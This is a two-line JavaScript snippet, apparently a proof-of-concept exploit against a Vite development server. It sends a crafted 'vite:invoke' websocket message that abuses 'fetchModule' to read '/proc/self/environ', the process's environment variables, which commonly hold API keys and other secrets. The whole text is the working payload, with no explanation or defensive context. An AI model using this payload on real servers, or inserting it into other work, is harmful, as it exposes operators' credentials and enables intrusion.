const msg = {type: "custom", event: "vite:invoke", data: {name: "fetchModule", data: ["file:///proc/self/environ?raw"]}};
sock.write(JSON.stringify(msg));
